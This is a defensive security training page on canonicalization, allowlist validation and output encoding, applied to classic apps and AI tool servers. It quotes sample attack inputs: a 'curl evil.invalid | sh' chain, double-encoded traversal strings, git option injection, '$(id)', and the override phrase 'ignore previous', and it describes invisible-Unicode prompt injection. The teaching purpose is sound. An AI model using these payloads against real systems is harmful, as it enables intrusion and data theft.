<!-- asp:meta id=F13 level=201 status=reviewed last_reviewed=2026-11 template=concept -->
# Input validation, output encoding & canonicalization

> **ASP-F13** · 🟡 201 · Status: ✅ Reviewed · Last reviewed: 2026-11

## TL;DR

**Validation** rejects bad inputs before logic runs, **output encoding** neutralizes characters when emitting to a downstream interpreter, and **canonicalization** resolves aliases, encodings, and symlinks *first* so checks see the same bytes the OS or parser actually runs. Skipping canonicalization creates instant filter bypasses in both classic apps and AI tool servers.

## 🧠 Everyday analogy

Suppose a border guard inspects the spelling of destinations on envelopes and rejects `"Vault"`. If an attacker writes `"V%61ult"`, uses Cyrillic `"Vаult"` (look-alike `а`), or sends a package addressed `"Mailbox → shortcut → Vault"`, checking the surface spelling *before* resolving aliases lets the package walk straight through.

## The picture

```mermaid
flowchart LR
    classDef untrusted fill:#ffebe9,stroke:#cf222e,color:#82071e
    classDef control fill:#fff8c5,stroke:#9a6700,color:#4d2d00
    classDef trusted fill:#dafbe1,stroke:#1a7f37,color:#116329

    In["🟥 Raw input<br/>URL · Unicode · symlink · flags"]:::untrusted -->|"1 · resolve once"| Can["🟨 Canonicalize & decode once<br/>pin dir_fd/O_NOFOLLOW · strip invisibles · explicit NFC"]:::control
    Can -->|"2 · strict check"| Val["🟨 Allowlist validation<br/>type · range · prefix on canonical form"]:::control
    Val -->|"3 · safe handoff"| Enc["🟩 Parameterize / Context-encode<br/>SQL bind · argv array · HTML escape"]:::trusted
```

Always decode at most once into one final representation first (and check symlink containment at open time), validate with a positive allowlist on that exact form, and pass values via structural separation or context-specific output encoding (`never re-normalize after validation`).

## How it works

### 1 · Three distinct layers (do not swap them)

| Defense layer | When it runs | Best approach | Classic mistake |
|---|---|---|---|
| **Canonicalization** | **First**, on entry (and pin fds at open) | Decode **once** (`reject double-encoded %252e`), apply `NFC` where canonical equivalence is needed (`never blindly mutate raw inputs with NFKC!`), and pin file opens via **`openat2(..., RESOLVE_BENEATH \| RESOLVE_NO_SYMLINKS)`** or `dir_fd` + **`O_NOFOLLOW`** (`K15`) | Validating `path.startswith("/safe")` before resolution, using `realpath()` alone with a symlink **TOCTOU (`CWE-367`/`CWE-59`)** race, or running `NFKC` inconsistently (`CVE-2025-53109`) |
| **Input validation** | After canonicalization | **Positive allowlists** (`^[a-z0-9-]{1,40}$`, enums, integer bounds) and **reject unencoded `%` / `NFKC` rewrites after validation** | **Denylists** ("block `../` or `rm`") or recursive decoding loops that allow double-encoding bypasses (`%252e%252e`) |
| **Output encoding / separation** | At the sink boundary | Parameterized SQL, `subprocess.run(argv, shell=False)`, HTML escaping, Markdown sanitization | Global "sanitize everything" once at login (HTML escaping breaks JSON, SQL, and CLI logic) |

### 2 · Path canonicalization, double-decoding & symlink TOCTOU

Even a single string check after naive path concatenation breaks across trust boundaries:

- **Prefix-match confusion:** Checking `canonical_path.startswith("/data/safe")` allows `/data/safe_secret/key.pem` because the string shares the prefix! Check path components cleanly (`Path.is_relative_to()`), then bind access atomically.
- **Symlink TOCTOU vs. kernel fd pinning:** Calling user-space `os.path.realpath()` *follows* symlinks and still leaves a **`Time-of-Check to Time-of-Use` (`CWE-367`/`CWE-59`)** window where an attacker swaps a directory for a symlink between validation and `open()` (`B16`, `CVE-2025-53109` & `CVE-2025-53110` in `@modelcontextprotocol/server-filesystem`). Eliminate the race cleanly using **kernel-enforced fd confinement**: `openat2(dir_fd, rel, RESOLVE_BENEATH | RESOLVE_NO_SYMLINKS)` on Linux or stepping component-by-component with **`os.open(..., os.O_NOFOLLOW, dir_fd=parent_fd)`** (`K15`, `A09`).
- **Double-decoding & normalization order:** Never decode twice (`urllib.parse.unquote` in middleware followed by framework decoding turns `%252e%252e%252f` into `%2e%2e/` after a first check passes -> `../` at the filesystem), and validate relative layout cleanly (`Terravision GHSA-m7rc-5c8j-747x //subfolder`).

### 3 · Unicode normalization (`NFC` vs. `NFKC`), invisibles & confusables

Unicode exposes three distinct hazards documented in **UTS #39** (*Unicode Security Mechanisms*, v18.0.0) and **UTS #55** (*Unicode Source Code Handling* — older **UTR #36** was stabilized in 2014):

1. **Invisible control & Tag characters (`U+E0000`–`U+E007F`):** Invisible to human reviewers rendering UTF-8 in browsers, PR diffs, or IDEs, while tokenizers convert every hidden code point into model instructions (`A03`, ASCII Smuggler).
2. **Bidirectional overrides (Trojan Source, `CVE-2021-42574`):** Bidi formatting marks (`U+202E` RLO) reorder displayed characters visually while keeping logical execution order unchanged — hiding malicious logic inside seemingly benign code or `.cursorrules` files.
3. **`NFKC` mutation hazard & confusable matching:** **`NFKC` (`Compatibility Decomposition`) silently mutates full-width/styled compatibility characters into security-sensitive ASCII metacharacters** (`U+FF0F` `／` -> `/`, `U+FF0E` `．` -> `.`, `U+FF07` `＇` -> `'`, `U+FF1C` `＜` -> `<`) — meaning running `NFKC` *after* validation re-introduces path traversal, XSS, or SQLi, while running `NFKC` on raw passwords/identifiers mutates user semantics! **Follow `UTS #39`:** apply strict confusable skeleton generation strictly for **identifier equality/collision checks**, *never* silently overwriting raw security strings with compatibility forms.

### 4 · Argument injection & the `shlex.split()` shell-lexer trap

Passing `shell=False` stops `; curl evil.invalid | sh`, yet two classic parsing traps remain:

- **Argument injection without shell metacharacters (`CWE-88`):** If a tool runs `["git", "diff", target]`, a string starting with `--output=/tmp/pwn` is parsed by `git` itself as an option flag, not a branch name (`CVE-2025-68144`). Require `--` end-of-options markers, strictly allowlist binary flags, and reject unexpected leading `-` arguments (`B10`, `K15`).
- **`shlex.split()` is NOT a shell validator (`B10`):** Never call Python's `shlex.split()` to "verify" commands bound for `/bin/sh -c`. `shlex.split()` is a lightweight POSIX quote/whitespace tokenizer — it leaves `$(id)`, backticks, `;curl`, unspaced `foo|bar`, `a>b` redirections, and bash process substitution `<(...)` inside returned tokens untouched for `/bin/sh` to execute! Pass `execve` `argv[]` arrays (`shell=False`) with per-binary flag/path allowlists, or use a genuine shell AST parser (`mvdan/sh` / `tree-sitter-bash`).

## 🤖 Why it matters for AI

- **Tokenizers read invisible bytes humans skip (`A03`):** Strip non-printable Unicode Tags (`U+E0000`–`U+E007F`) and bidi overrides (`K22`) before feeding external documents into an LLM context window.
- **Deterministic tool guards live at the boundary (`K15`):** An LLM generates arbitrary JSON arguments; strict JSON schemas, canonical path confinement (`Lab L08`), and end-of-options checks stop traversal and argument injection even when the prompt is hijacked.
- **CLI wrappers leak through shell & option parsing (`B10`, `B17`):** Prefix allowlists (`startswith("git status")`) collapse when shell chaining (`&&`), ANSI escapes, or option flags slip past canonical parsing.

## Common misconceptions

- **Misconception:** "Denylisting words like `'ignore previous'` or `'../'` provides meaningful protection." **Correction:** Attackers encode, split across tokens (`ign` + `ore`), swap look-alike Unicode code points, or append `....//` (`CVE-2025-53110`). Only canonicalize-then-allowlist works deterministically.
- **Misconception:** "Passing `shell=False` eliminates command and argument injection inside MCP tools." **Correction:** Disabling the shell stops `;` chaining, not option flags (`--output=`, `--config=`) consumed directly by `git`, `tar`, or `rsync` (`CWE-88`).

## ✅ Check yourself

<details><summary>Question 1: Why does `os.path.abspath("/safe" + "/../etc/passwd")` work differently from string `startswith("/safe")` before normalization?</summary>

Before resolution, the literal string starts with `"/safe"`. Only resolving `..` and symlinks (`os.path.realpath`) reveals the target is actually `/etc/passwd`, and checking component containment (`Path.is_relative_to`) avoids partial folder-name prefix matches like `/safe_secrets`.

</details>

<details><summary>Question 2: Why is `UTR #36` no longer the primary Unicode security specification to cite?</summary>

Unicode stabilized `UTR #36` in 2014; active guidance for confusables, skeleton matching, and source-code visibility now lives in **UTS #39** (*Unicode Security Mechanisms*) and **UTS #55** (*Unicode Source Code Handling*).

</details>

<details><summary>Question 3: How does argument injection succeed even when an AI tool avoids `/bin/sh` (`shell=False`)?</summary>

The target binary (such as `git` or `find`) parses any argument beginning with `-` or `--` as an option flag unless separated by `--` or blocked by an allowlist, allowing unintended file writes or command switches (`CWE-88`).

</details>

## Further reading

- [Unicode Technical Standard #39 — Unicode Security Mechanisms](https://www.unicode.org/reports/tr39/)
- [Boucher & Anderson (USENIX Security 2023), *Trojan Source: Invisible Vulnerabilities*](https://www.usenix.org/conference/usenixsecurity23/presentation/boucher)
- [Cymulate, *EscapeRoute: CVE-2025-53109 / CVE-2025-53110*](https://cymulate.com/blog/cve-2025-53109-53110-escaperoute-anthropic/)
- [A03 · Hidden-channel injection](../04-attack-classes/A03-hidden-channel-injection/README.md) · [Lab L08 · Path traversal](../labs/L08-path-traversal/README.md) · [Lab L14 · Unicode smuggling](../labs/L14-unicode-smuggling/README.md)

---
<!-- BEGIN:NAV -->
[⬅ Prev: F12 · The injection family tree](F12-injection-family-tree.md) · [📚 Part 1](README.md) · [Next: F14 · Classic web vulnerabilities you will meet again in AI tools ➡](F14-classic-web-vulns.md) · [🏠 Home](../README.md)
<!-- END:NAV -->
